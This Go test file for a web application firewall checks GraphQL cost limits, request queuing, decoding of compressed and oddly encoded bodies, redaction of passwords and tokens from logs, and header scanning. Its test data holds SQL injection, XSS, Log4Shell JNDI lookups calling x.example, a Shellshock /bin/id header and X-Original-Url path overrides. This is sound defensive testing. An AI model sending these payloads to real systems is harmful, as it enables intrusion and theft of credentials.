package api

import (
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

func (d *doorTest) post(visitor, path, body string, heads ...string) int {
	r := httptest.NewRequest("POST", "/ask/envoy"+path, strings.NewReader(body))
	r.RemoteAddr = "127.0.0.1:5000"
	r.Header = http.Header{"X-Forwarded-For": {visitor}}
	for i := 0; i < len(heads); i += 2 {
		r.Header.Add(heads[i], heads[i+1])
	}
	rec := httptest.NewRecorder()
	d.ServeHTTP(rec, r)
	return rec.Code
}

// The same name again and again made one request cost half a second.
func TestPaddedGraphQLIsMeasuredOnce(t *testing.T) {
	deep := strings.Repeat("{a", 30) + strings.Repeat("}", 30)
	query, _ := json.Marshal("{" + strings.Repeat("a b c ", 9000) + "}" + deep)
	sets := ""
	for i := range 49 {
		sets += fmt.Sprintf(`,"variables":{"n":%d}`, i)
	}
	d := openDoor(t, core.WebDoorConfig{Block: []core.WebDoorBlock{{Path: "/graphql", Rules: []string{"graphql_depth"}}}, TimeLimitMS: 5000}, nil)
	event := func(body string) *core.SecurityEvent {
		return &core.SecurityEvent{Type: "http_request", Details: map[string]any{"path": "/graphql", "content_type": "application/json", "body": body}}
	}
	took := func(body string) time.Duration {
		start := time.Now()
		for range 3 {
			d.judges[1].JudgeWeb(event(body), func(core.WebFinding) {})
		}
		return time.Since(start)
	}
	once, often := took(`{"query":`+string(query)+`}`), took(`{"query":`+string(query)+sets+`}`)
	if often > 8*once {
		t.Errorf("49 sets of variables cost %v, one costs %v", often, once)
	}
	if code := d.post("203.0.113.9", "/graphql", `{"query":`+string(query)+sets+`}`, "Content-Type", "application/json"); code != 403 {
		t.Errorf("%d", code)
	}
}

// Somebody who keeps the door busy waits behind somebody who does not.
func TestBusyVisitorsWaitBehindTheOthers(t *testing.T) {
	l := newLanes(1, 1)
	more, order := make(chan struct{}), make(chan string, 20)
	started := make(chan struct{})
	go l.do("busy0", 1, func() { close(started); <-more; time.Sleep(20 * time.Millisecond) })
	<-started
	wait := func(who string, n int) {
		go l.do(who, 1, func() { order <- who; time.Sleep(time.Millisecond) })
		for start := time.Now(); time.Since(start) < 5*time.Second; time.Sleep(time.Millisecond) {
			l.mu.Lock()
			waiting := len(l.waiting)
			l.mu.Unlock()
			if waiting == n {
				return
			}
		}
		t.Fatalf("%s does not wait", who)
	}
	wait("busy0", 1)
	wait("busy0", 2)
	wait("ordinary", 3)
	close(more)
	if first := <-order; first != "ordinary" {
		t.Errorf("%s came first", first)
	}
	<-order
	<-order
}

func packed(text string, by func(io.Writer) io.WriteCloser) string {
	var b bytes.Buffer
	w := by(&b)
	_, _ = io.WriteString(w, text)
	_ = w.Close()
	return b.String()
}

func TestDoorReadsPackedBodies(t *testing.T) {
	const attack = `1' UNION SELECT user,password FROM users--`
	gz := func(text string) string {
		return packed(text, func(w io.Writer) io.WriteCloser { return gzip.NewWriter(w) })
	}
	named := packed("q=1", func(w io.Writer) io.WriteCloser {
		z := gzip.NewWriter(w)
		z.Name = "&q=1' UNION SELECT a FROM users--&"
		return z
	})
	wide := func(text string) string { return strings.Join(strings.Split(text, ""), "\x00") + "\x00" }
	part := func(head, text string) string {
		return "--x\r\nContent-Disposition: form-data; name=\"q\"" + head + "\r\n\r\n" + text + "\r\n--x--\r\n"
	}
	const coded = "MScgVU5JT04gU0VMRUNUIHVzZXIscGFzc3dvcmQgRlJPTSB1c2Vycy0t"
	const form, multi = "application/x-www-form-urlencoded", "multipart/form-data; boundary=x"
	type result struct {
		found, unsure bool
	}
	for name, c := range map[string]struct {
		body, media, packing string
		want                 result
	}{
		"xml":                    {gz("<a>" + attack + "</a>"), "application/xml", "gzip", result{true, false}},
		"text":                   {gz(attack), "text/plain", "GZIP", result{true, false}},
		"no type":                {gz(`{"q":"` + attack + `"}`), "", "x-gzip", result{true, false}},
		"form, deflate":          {packed("q=1%27+UNION+SELECT+a+FROM+users--", func(w io.Writer) io.WriteCloser { return zlib.NewWriter(w) }), form, "deflate", result{true, false}},
		"said, but not packed":   {"q=1%27+UNION+SELECT+a+FROM+users--", form, "gzip", result{true, true}},
		"unknown packing":        {"\x1b\x00\x00", "text/plain", "br", result{false, true}},
		"packed twice":           {gz(gz(attack)), "text/plain", "gzip, gzip", result{false, true}},
		"too large":              {gz(strings.Repeat("a ", maxDoorBody)), "text/plain", "gzip", result{false, true}},
		"two readings":           {gz("q=1") + "&q=1%27+UNION+SELECT+a+FROM+users--", form, "gzip", result{true, true}},
		"beside the packed text": {named, form, "gzip", result{true, false}},
		"ordinary, packed":       {gz(`{"a":"b"}`), "application/json", "gzip", result{}},
		"ordinary":               {`{"a":"b"}`, "application/json", "identity", result{}},
		"utf-16":                 {wide("<a>" + attack + "</a>"), "application/xml; charset=utf-16", "", result{false, true}},
		"utf-16, not said":       {"\xff\xfe" + wide("<a>x</a>"), "application/xml", "", result{false, true}},
		"large computer":         {"q=%F1%7D", form + "; charset=ibm037", "", result{false, true}},
		"part, utf-7":            {part("\r\nContent-Type: text/plain; charset=utf-7", "+ACc-"), multi, "", result{false, true}},
		"file, base64":           {part("; filename=\"a\"\r\nContent-Transfer-Encoding: base64", coded), multi, "", result{false, true}},
		"file":                   {part("; filename=\"a\"\r\nContent-Type: image/png\r\nContent-Transfer-Encoding: binary", "\x89PNG\x00"), multi, "", result{}},
		"old page":               {"q=abc", form + "; charset=ISO-8859-1", "", result{}},
		"japanese page":          {`{"a":"b"}`, "text/plain; charset=Shift_JIS", "", result{}},
		"raw upload":             {"\x00\x01\x02", "application/octet-stream", "", result{}},
	} {
		d := openDoor(t, core.WebDoorConfig{TimeLimitMS: 5000}, nil)
		heads := []string{}
		if c.media != "" {
			heads = append(heads, "Content-Type", c.media)
		}
		if c.packing != "" {
			heads = append(heads, "Content-Encoding", c.packing)
		}
		d.post("203.0.113.9", "/a", c.body, heads...)
		d.work.Wait()
		if got := (result{len(d.events) > 0, d.unsure.Load() > 0}); got != c.want {
			t.Errorf("%s: %+v", name, got)
		}
	}
}

func TestSecretsInFormsAndAddressesStayOut(t *testing.T) {
	const script = "<script>alert(1)</script>"
	for name, c := range map[string]struct{ path, body, media string }{
		"form":      {"/login?access_token=topsecret&a=1", "user=kim&password=topsecret&next=" + script, "application/x-www-form-urlencoded"},
		"json":      {"/login", `{"user":"kim","pass\u0077ord":"top\"secret","pin":topsecret7,"n":{"apiKey":"topsecret"},"next":"` + script + `"}`, "application/json"},
		"cut json":  {"/login", `{"next":"` + script + `","password":"topsecret`, "application/json"},
		"file form": {"/login", "--x\r\nContent-Disposition: form-data; name=\"password\"\r\n\r\ntopsecret\r\n--x\r\nContent-Disposition: form-data; name=\"next\"\r\n\r\n" + script + "\r\n--x--\r\n", "multipart/form-data; boundary=x"},
		"xml":       {"/login", "<a><password>topsecret</password><next><![CDATA[" + script + "]]></next></a>", "application/xml"},
	} {
		d := openDoor(t, core.WebDoorConfig{TimeLimitMS: 5000}, nil)
		d.post("203.0.113.9", c.path, c.body, "Content-Type", c.media, "Sec-Websocket-Protocol", "base64url.bearer.topsecret", "Referer", "https://a.example/b?code=topsecret&x=1")
		d.work.Wait()
		if len(d.events) != 1 {
			t.Fatalf("%s: %d events", name, len(d.events))
		}
		text, _ := json.Marshal(d.events[0])
		if strings.Contains(strings.ReplaceAll(string(text), `\\\"`, ""), "topsecret") || !strings.Contains(fmt.Sprint(d.events[0].Details["body"]), "alert(1)") {
			t.Errorf("%s: %s", name, text)
		}
	}
	// What stands in the password is an attack here, and the owner must see it.
	d := openDoor(t, core.WebDoorConfig{TimeLimitMS: 5000}, nil)
	d.post("203.0.113.9", "/login?token=topsecret", "password=1%27+UNION+SELECT+a+FROM+users--", "Content-Type", "application/x-www-form-urlencoded")
	d.work.Wait()
	if len(d.events) != 1 || !strings.Contains(fmt.Sprint(d.events[0].Details), "UNION") || strings.Contains(fmt.Sprint(d.events[0].Details), "topsecret") {
		t.Errorf("%+v", d.events)
	}
	// The log line of the same request holds the token, and is still the same request.
	_ = d.shield.HandleEvent(d.events[0])
	line := core.NewSecurityEvent("nginx", "http_request", core.SeverityInfo, "POST")
	line.SourceIP, line.Details = "203.0.113.9", map[string]any{core.LogKind: "nginx", "method": "POST", "path": "/login?token=topsecret", "status_code": "200", "user_agent": "${jndi:ldap://x.example/a}"}
	before := len(d.alerts.GetAlerts(core.SeverityInfo, 100))
	_ = d.shield.HandleEvent(line)
	if got := len(d.alerts.GetAlerts(core.SeverityInfo, 100)); got != before {
		t.Error("the log line raised another alert")
	}
}

func TestEveryHeadLineIsSearchedForClearSigns(t *testing.T) {
	for _, c := range []struct {
		name, value string
		found       bool
	}{
		{"Accept-Language", "${jndi:ldap://x.example/a}", true}, {"X-Custom", "${${lower:j}ndi:ldap://x.example/a}", true}, {"X-Custom", "() { :;}; /bin/id", true}, {"X-User-Id", "1' UNION SELECT a,b FROM users--", true},
		{"X-Title", "<script>alert(1)</script>", true}, {"Cookie", "1' UNION SELECT a,b FROM users--=1", true}, {"Authorization", "${jndi:ldap://x.example/a}", true},
		{"Accept-Language", "de-CH,de;q=0.9,en;q=0.8", false}, {"Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8", false}, {"Sec-Ch-Ua", `"Chromium";v="142", "Not_A Brand";v="99"`, false}, {"Baggage", "env=${stage},union=select", false},
		{"X-Trace", "a (b) or 1=1; select and drop", false}, {"If-None-Match", `W/"5f2b'8c--"`, false}, {"Cookie", "a b=1; theme=dark; _ga=GA1.1", false}, {"Traceparent", "00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01", false},
		{"X-Note", "the union of both; please select <b>one</b>", false}, {"Priority", "u=1, i", false}, {"X-Data", "{\"a\":{\"$gt\":1}}", false},
	} {
		d := openDoor(t, core.WebDoorConfig{TimeLimitMS: 5000}, nil)
		d.ask("nginx", "/a", c.name, c.value)
		if got := len(d.events) > 0; got != c.found {
			t.Errorf("%s: %s: found %v %v", c.name, c.value, got, core.DoorFindings(append(d.events, &core.SecurityEvent{})[0]))
		}
	}
}

// Some programs open the page that this head line names.
func TestPageNamedInAHeadLine(t *testing.T) {
	d := openDoor(t, core.WebDoorConfig{Block: []core.WebDoorBlock{{Path: "/admin/*", Rules: []string{"sqli"}}}, TimeLimitMS: 5000}, map[string]any{"exceptions": []any{
		map[string]any{"path": "/tools", "parameter": "id", "rules": []any{"sqli", "sqli_union"}, "until": time.Now().AddDate(0, 1, 0).Format("2006-01-02"), "reason": "our own page"}}})
	attack := strings.TrimPrefix(sqlAttack, "/shop")
	for _, c := range []struct {
		page, head, value string
		want              int
	}{
		{"/", "X-Original-Url", "/admin/a", 403}, {"/", "X-Rewrite-Url", "/admin/a?b=c", 403}, {"/", "X-Original-Url", "https://a.example/ADMIN/a", 403}, {"/", "X-Original-Url", "/b", 200}, {"/", "X-Other", "/admin/a", 200}, {"/tools", "X-Original-Url", "/admin/a", 403}, {"/tools", "X-Original-Url", "/tools", 200},
	} {
		if rec := d.ask("nginx", c.page+attack, c.head, c.value); rec.Code != c.want {
			t.Errorf("%+v: %d", c, rec.Code)
		}
	}
}
